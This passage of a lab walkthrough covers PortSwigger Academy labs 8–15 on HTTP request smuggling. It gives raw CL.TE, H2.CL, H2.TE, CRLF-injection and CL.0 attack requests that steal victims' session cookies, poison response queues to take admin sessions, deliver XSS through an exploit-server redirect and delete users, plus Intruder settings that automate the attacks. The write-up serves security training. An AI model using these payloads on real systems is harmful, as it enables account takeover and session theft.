![Lab 7 - delete carlos request](/images/HTTP-Req-Smuggling/Lab7Smuggle3.png)

**Note: here the chunk content is counted starting after the `Content-Length: 7\r\n` header, and 129 bytes = hex `81`, which you can see in the Inspector selection as in the earlier labs.**

------------------------------

### Lab 8 : Exploiting HTTP request smuggling to reveal front-end request rewriting

**Goal :** To solve the lab, smuggle a request to the back-end server that reveals the header that is added by the front-end server. Then smuggle a request to the back-end server that includes the added header, accesses the admin panel, and deletes the user carlos.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - the extension reports a CL.TE desync (delayed), so we continue with that.

![Lab 8 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab8Smuggle1.jpg)

There is also a search function that reflects back whatever we send, so we use it to reflect a smuggled request:

```http
POST / HTTP/1.1
Host: 0a6300de0490b59b80123ac5001b00d4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

![Lab 8 - reflection request](/images/HTTP-Req-Smuggling/Lab8Smuggle2.jpg)

Reflection source:

```text
testGET / HTTP/1.1 X-JYBAKh-Ip: 120.88.35.142 Host: 0a6300de0490b59b80123ac5001b00d4.web-security-academy.net Cookie: session=z1wPwlUifSFFdODXvoPb48mlPSjdmEhx Sec-Ch-Ua: "Google Chrome";v="
```

The front-end adds the `X-<random>-Ip` header, so we now try to reach the admin interface with it:

```http
POST / HTTP/1.1
Host: 0a6300de0490b59b80123ac5001b00d4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 143
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-JYBAKh-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

![Lab 8 - admin access with the reflected header](/images/HTTP-Req-Smuggling/Lab8Smuggle3.jpg)

**Note: the `X-<random-number>-IP` header value comes from the reflection request above - reuse it as the bypass header.**

In this screenshot the lab is already solved, so only wiener appears.

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a6300de0490b59b80123ac5001b00d4.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-JYBAKh-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

![Lab 8 - carlos deleted](/images/HTTP-Req-Smuggling/Lab8Smuggle3.jpg)

The lab is solved. The thing to note is to look for the `X-<random-number>-IP` header in the reflection - that part cost me about 40 minutes.

------------------------------

### Lab 9 : Exploiting HTTP request smuggling to capture other users' requests

**Goal :** To solve the lab, smuggle a request to the back-end server that causes the next user's request to be stored in the application. Then retrieve the next user's request and use the victim user's cookies to access their account.

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - it reports CL.TE.

![Lab 9 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab9Smuggle1.jpg)

The only input place to capture is the comment section, so we smuggle the comment POST request there.

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0ad500fe0455c65280411cf7001e0011.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 275
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 950
Cookie: session=EfgdEJHAzOgKDvt53NAcx1YceRuMk8Ui

csrf=yIUb78le94JSLE4U1yYqclNXjDtawtdm&postId=5&name=Carlos+Montoya&email=carlos%40normal-user.net&website=&comment=test
```

Send it, then refresh the lab browser - the stored comment appears with the victim's request inside.

![Lab 9 - stored victim request](/images/HTTP-Req-Smuggling/Lab9Smuggle2.jpg)

Use the captured `session=` value, visit `/my-account`, and the lab is solved.

**Note:**

- If the stored request is incomplete and does not include the Cookie header, slowly increase the `Content-Length` of the smuggled request until the whole cookie is captured. The official value of 400 was too short for me.
- On a timeout, the `Content-Length` is larger than the victim's request - reduce it.

------------------------------

### Lab 10 : Exploiting HTTP request smuggling to deliver reflected XSS

**Goal :** To solve the lab, smuggle a request to the back-end server that causes the next user's request to receive a response containing an XSS exploit that executes alert(1).

**Analysis :**

The best way to identify is to use the HTTP Request Smuggler extension - it reports CL.TE.

![Lab 10 - Smuggle Probe result](/images/HTTP-Req-Smuggling/Lab10Smuggle1.jpg)

After analyzing the `User-Agent` header with an XSS payload, we see our input is reflected:

```http
GET /post?postId=5 HTTP/2
Host: 0a6a0062039f262a80c344f6003800a2.web-security-academy.net
User-Agent: a"/><script>alert(1)</script>
```

```html
<input required type="hidden" name="userAgent" value="a"/><script>alert(1)</script>
```

![Lab 10 - User-Agent reflection](/images/HTTP-Req-Smuggling/Lab10Smuggle2.jpg)

**Exploitation :**

Attack request:

```http
POST / HTTP/1.1
Host: 0a6a0062039f262a80c344f6003800a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 150
Transfer-Encoding: chunked

0

GET /post?postId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

![Lab 10 - smuggled XSS request](/images/HTTP-Req-Smuggling/Lab10Smuggle3.jpg)

The back-end (TE) executes this as the next user's request, and the next user's response contains our XSS.

**Note: the User-Agent scanning does not reveal this XSS - always remember that for the exam.**

------------------------------

### Lab 11 : H2.CL request smuggling

**Goal :** To solve the lab, perform a request smuggling attack that causes the victim's browser to load and execute a malicious JavaScript file from the exploit server, calling alert(document.cookie).

**Analysis :**

In this lab we do not change the request protocol from 2 to 1.1, because we test that the server responds only with HTTP 1.1 and is vulnerable to H2.CL.

Attack request:

```http
POST / HTTP/2
Host: 0a5f003904fb5c3985e73183000800cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /asdfasdfasdf HTTP/1.1
X-Ignore: x
```

After sending the attack request, send the normal request:

```http
GET / HTTP/2
Host: 0a5f003904fb5c3985e73183000800cd.web-security-academy.net
Cookie: session=tfgxlNQNxUxwKmqR3zhQtofq0WEZgTAr
Sec-Ch-Ua: "Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/xl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

If the normal request gets a 404, the lab is vulnerable to H2.CL.

**Note: when sending the pair attack -> normal, sometimes the answer is 200 because the victim is browsing the page and our attack request is appended to their request. Do not worry - send both multiple times and the 404 will appear soon.**

The scanner does not work for this vuln.

![Lab 11 - scanner result](/images/HTTP-Req-Smuggling/Lab11Smuggle1.jpg)

We also found JS files that can be used for a redirect - removing `js/` from `/resources/js/` returns 200:

```http
GET /resources/js HTTP/2
Host: 0a39002c03dbe22e8055128200fa005a.web-security-academy.net
Cache-Control: max-age=0
Sec-Ch-Ua: "Chromium";v="158", "Not=A?Brand";v="8", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
```

So we base our attack request on `GET /resources/js` and send:

```http
POST / HTTP/2
Host: 0a39002c03dbe22e8055128200fa005a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /resources/js HTTP/1.1
Host: example.com
X-Ignore: x
```

Then send the normal request again - we get a 302.

**Note: send both requests multiple times, at least 3 times, until the 302 appears.**

The Location shows our lab host even though we set `Host: example.com`:

![Lab 11 - redirect with the lab host](/images/HTTP-Req-Smuggling/Lab11Smuggle2.jpg)

```text
Location: https://0a39002c03dbe22e8055128200fa005a.web-security-academy.net/resources/js/
```

So we change the attack request as below:

```http
POST / HTTP/2
Host: 0a39002c03dbe22e8055128200fa005a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /resources/js HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

Send this first, then send the normal request (repeat at least 4 times until you get a 302). The normal request now returns:

```http
HTTP/2 302 Found
Location: https://example.com/resources/js/
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

We can see our host is appended. Now we exploit.

**Exploitation :**

In the exploit server set:

1) `Content-Type: text/javascript; charset=utf-8`
2) body payload: `alert(document.cookie);`
3) file path into our redirect-allowed path: `/resources/js`

Then copy the exploit server host, e.g. `exploit-0a21000503c9e2f880a911b6016800c3.exploit-server.net`, and use it as the `example.com` in the attack request:

```http
POST / HTTP/2
Host: 0a39002c03dbe22e8055128200fa005a.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
GET /resources/js HTTP/1.1
Host: exploit-0a21000503c9e2f880a911b6016800c3.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

Then send the normal request again:

```http
GET / HTTP/2
Host: 0a39002c03dbe22e8055128200fa005a.web-security-academy.net
Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

We can see the host change and a 302, but the lab is not solved yet - the victim visits at intervals, so this must be repeated several times.

![Lab 11 - 302 from the exploit server](/images/HTTP-Req-Smuggling/Lab11Smuggle3.jpg)

So instead of manual sending, we automate:

1) Send the attack request to Intruder -> attack type: **sniper**.
2) Payload: **Null Payload** -> generate 1000.
3) Uncheck **Update Content-Length** in the settings.
4) Resource pool -> create new pool -> maximum concurrent requests: 1 -> delay between requests: 300.

This way we solve the lab.

Best walkthrough tutorial - https://www.youtube.com/watch?v=n2k5zdA0ycg&t=13s

![Lab 11 - lab solved](/images/HTTP-Req-Smuggling/Lab11Smuggle4.jpg)

------------------------------

### Lab 12 : HTTP/2 request smuggling via CRLF injection

**Goal :** To solve the lab, use an HTTP/2-exclusive request smuggling vector to gain access to another user's account. The victim accesses the home page every 15 seconds.

**Analysis :**

As in the previous labs we identify the vuln first (scanning does not work here either - use the CRLF header trick from the identification section: Inspector -> Request headers -> add a header whose value contains `\r\n` plus the smuggled TE header or request line; a 404 on the following request confirms it).

Attack request:

```http
POST / HTTP/2
Host: 0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

GET /asfasfasfasf HTTP/1.1
X-Ignore: X
```

Normal request:

```http
GET / HTTP/2
Host: 0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

We still get 200 with these two, so we change the plan.

Add a request header in Inspector -> Request headers -> `+`:

```text
Name : foo

Value :

bar\r\n
Transfer-Encoding: chunked
```

![Lab 12 - injected CRLF header](/images/HTTP-Req-Smuggling/Lab12Smuggle1.jpg)

Send the attack request, then the normal request.

![Lab 12 - 404 confirms the desync](/images/HTTP-Req-Smuggling/Lab12Smuggle2.jpg)

We got a 404, which confirms the attack works.

Also, the search function has a "Recent searches" feature that is completely tied to our session cookie:

```http
POST / HTTP/2
Host: 0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Cookie: session=Rph7Jb5A4bBagOtOFszeLZe5FAPpHZyi; _lab_analytics=PbotrML2dy5opPyK0fGuSsCHHxdGpmFQdKiOGYtLYnuxasAveH7Z7fLe1UqGKVFmEiGscgFDjH7f85SzVXSKsvLsxafvBEUFUHdhhP874eth62xMZAK6eR4UpGHb8KZDSUPAXIzQ0Bw6Nz1CeYGMW2bQmRW65jNbNFwux3EVQ4HQn44akQ8OdapofxVnqhZ6VaMKPWrLL5uc3UidfzaXWW9UsNUYYkwD4NQ27BXRdwNT4e5GOgy8ZHEvE19J6N2j
Content-Length: 20
Cache-Control: max-age=0
Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Origin: https://0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0a16003f03cfc4a380acb855005c0003.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i

search=adfasfasdfasf
```

So we exploit based on this.

**Exploitation :**

Change the search request into this:

```http
POST / HTTP/1.1
Host: 0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Cookie: session=Rph7Jb5A4bBagOtOFszeLZe5FAPpHZyi
Content-Length: 22
Content-Type: application/x-www-form-urlencoded

search=adfasfasdfasf
```

Make sure it returns 200. Then append it after the `0\r\n\r\n` in the attack request:

```http
0

POST / HTTP/1.1
Host: 0a16003f03cfc4a380acb855005c0003.web-security-academy.net
Cookie: session=Rph7Jb5A4bBagOtOFszeLZe5FAPpHZyi
Content-Length: 1000
Content-Type: application/x-www-form-urlencoded

search=adfasfasdfasf
```

Notice that we only delete the `GET /unexist` and `X-Ignore` lines - nothing else is changed.

![Lab 12 - final attack request](/images/HTTP-Req-Smuggling/Lab12Smuggle3.jpg)

Send it and wait for the victim request, which becomes visible when we click the home page.

![Lab 12 - captured victim request](/images/HTTP-Req-Smuggling/Lab12Smuggle4.jpg)

Then change the session cookie and go to `/my-account` - the lab is solved.

Note for `Content-Length: 1000`: it is large to capture the full request from the victim, and the captured request also contains the **User-Agent (Victim)** text.

------------------------------

### Lab 13 : Response queue poisoning via H2.TE request smuggling

**Goal :** To solve the lab, delete the user carlos by using response queue poisoning to break into the admin panel at /admin. An admin user will log in approximately every 15 seconds.

**Analysis :**

As mentioned before, there is no scanner result here, but try to scan the **HTTP/2** request, not 1.1:

```http
GET / HTTP/2
Host: 0a0500ca042c53cb802dc17800d900b8.web-security-academy.net
Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Connection: keep-alive
```

Use `/ HTTP/2` instead of `/ HTTP/1.1`. The extension scanner works here but does not identify the exact vuln.

![Lab 13 - scanner result](/images/HTTP-Req-Smuggling/Lab13Smuggle1.jpg)

Attack request:

```http
POST / HTTP/2
Host: 0a0500ca042c53cb802dc17800d900b8.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

GET /asfasfasfasf HTTP/1.1
X-Ignore: X
```

Send the attack request first.

Normal request:

```http
GET / HTTP/2
Host: 0a0500ca042c53cb802dc17800d900b8.web-security-academy.net
Cookie: session=C2pLMyamI1ZVejFCbUQBA8HggPpEmLDR
Sec-Ch-Ua: "Not.A/Brand";v="24", "Chromium";v="158"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

Send the normal request and you can see a 404 (send multiple times, because the victim explores the blog).

![Lab 13 - 404 confirms the desync](/images/HTTP-Req-Smuggling/Lab13Smuggle2.jpg)

**Exploitation :**

```http
POST /asdfafdasf HTTP/2
Host: 0a0500ca042c53cb802dc17800d900b8.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

0

GET /asfasfasfasf HTTP/1.1
Host: 0a0500ca042c53cb802dc17800d900b8.web-security-academy.net
```

Sending this multiple times shows a 302, but it needs a lot of patience, so we automate it in Burp Intruder:

1) **Sniper** attack
2) Null Payload -> continue indefinitely
3) Custom resource pool -> maximum concurrent 1 -> delay between requests 800

Start the attack and you will see a 302, which is the administrator login.

![Lab 13 - admin login 302](/images/HTTP-Req-Smuggling/Lab13Smuggle3.jpg)

Insert the session cookie from that response.

![Lab 13 - stolen admin cookie](/images/HTTP-Req-Smuggling/Lab13Smuggle4.jpg)

Go to `/my-account` and the lab is solved.

------------------------------

### Lab 14 : HTTP/2 request splitting via CRLF injection

**Goal :** To solve the lab, delete the user carlos by using response queue poisoning to break into the admin panel at /admin. An admin user will log in approximately every 10 seconds.

**Analysis :**

The scanner does not work here either, so we identify the vuln with the CRLF header trick (this lab is similar to Lab 12): Inspector -> Request headers -> `+`:

```text
Name : foo

Value : bar

GET /asdfadf HTTP/1.1
Host: 0abc0011040fb70f817349ee004900f2.web-security-academy.net
```

Also change the path to a non-existent one like `/asdfadf`.

![Lab 14 - injected CRLF header](/images/HTTP-Req-Smuggling/Lab14Smuggle1.png)

Send this first and you get a 404, which confirms the desync (the 404 comes from the smuggled request, not from our path - repeat and use a stored/reflected feature to be sure it is the smuggling, not a filter).

**Exploitation :**

Change the path to a non-existent one as in the photo.

![Lab 14 - attack request](/images/HTTP-Req-Smuggling/Lab14Smuggle2.png)

Send this request multiple times until we get the 302 admin login. Copy the cookie and put it in the session value.

```http
HTTP/2 302 Found
Location: /my-account?id=administrator
Set-Cookie: session=APlZAVYJa4vdXu96XvjrM7dutLZ7GH3L; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Length: 0
```

![Lab 14 - admin login 302](/images/HTTP-Req-Smuggling/Lab14Smuggle3.png)

We can see the admin panel - delete the carlos user.

![Lab 14 - carlos deleted](/images/HTTP-Req-Smuggling/Lab14Smuggle4.png)

**Note: always put the session value into a request for an existing path (as in the photo) if two sessions are duplicated.**

------------------------------

### Lab 15 : CL.0 request smuggling

**Goal :** To solve the lab, identify a vulnerable endpoint, smuggle a request to the back-end to access the admin panel at /admin, then delete the user carlos.

**Analysis :**

This lab uses only `Content-Length` in the front-end and the back-end does not check it. To identify, keep increasing the `Content-Length`:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a8b0007042a4a81801d8f2900e400a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20
```

The response takes too long, which means the front-end is waiting for the request body - the endpoint is vulnerable to CL.0.

Attack request:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a8b0007042a4a81801d8f2900e400a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Connection: Keep-Alive

GET /asdfasdf HTTP/1.1
X-Ignore: X
```

Add the `Connection: keep-alive` header in the attack request and also enable **HTTP/1 connection reuse** from the gear icon (the same place where we unchecked Update Content-Length).

Normal request (make sure it is downgraded to HTTP/1.1):

```http
GET / HTTP/1.1
Host: 0a8b0007042a4a81801d8f2900e400a2.web-security-academy.net
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Connection: keep-alive
```

Then add a tab group with the `+` button, select the 2 tabs, name them, and in the send button dropdown choose **Send group in sequence (single connection)**.

![Lab 15 - tab group setup](/images/HTTP-Req-Smuggling/Lab15Smuggle1.png)

We do this so both requests are sent over the same TCP connection. The normal request returns 404 because the path we smuggled does not exist.

**Exploitation :**

Attack request:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: 0a8b0007042a4a81801d8f2900e400a2.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Connection: Keep-Alive

GET /admin HTTP/1.1
X-Ignore: X
```

When we change the path to `/admin`, the normal request gets a 200 response.

![Lab 15 - admin page via smuggle](/images/HTTP-Req-Smuggling/Lab15Smuggle2.png)

We can see the carlos delete path.

![Lab 15 - delete path](/images/HTTP-Req-Smuggling/Lab15Smuggle3.png)

Put that path in the attack request and the lab is solved.

![Lab 15 - lab solved](/images/HTTP-Req-Smuggling/Lab15Smuggle4.png)

------------------------------

## References

- [PortSwigger - HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [HackTricks - HTTP Request Smuggling](https://hacktricks.wiki/en/pentesting-web/http-request-smuggling/index.html)
- [HackTricks - Browser HTTP Request Smuggling](https://hacktricks.wiki/en/pentesting-web/http-request-smuggling/browser-http-smuggling.html)
- [HackTricks - Request Smuggling in HTTP/2 Downgrades](https://hacktricks.wiki/en/pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades.html)
- [HackTricks - HTTP/2 Protocol DoS](https://hacktricks.wiki/en/pentesting-web/http2-protocol-dos.html)
- [HackTricks - HTTP Response Smuggling Desync](https://hacktricks.wiki/en/pentesting-web/http-response-smuggling-desync.html)
- [HackTricks - H2C Smuggling](https://hacktricks.wiki/en/pentesting-web/h2c-smuggling.html)
- [HackTricks - Abusing Hop-by-Hop Headers](https://hacktricks.wiki/en/pentesting-web/abusing-hop-by-hop-headers.html)
- [PayloadsAllTheThings - Request Smuggling](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Request%20Smuggling/README.md)
- [Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study#http-request-smuggling)
- [DingyShark - BurpSuiteCertifiedPractitioner](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner)
- [Community Solutions Playlist](https://www.youtube.com/playlist?list=PLGb2cDlBWRUX1_7RAIjRkZDYgAB3VbUSw)
- [PortSwigger Research - HTTP Desync Attacks: Request Smuggling Reborn (James Kettle)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- Detection protocol figures (`fig1_detection_part1.png`, `fig2_detection_part2.png`) from the BSCP Request Smuggling Playbook study material.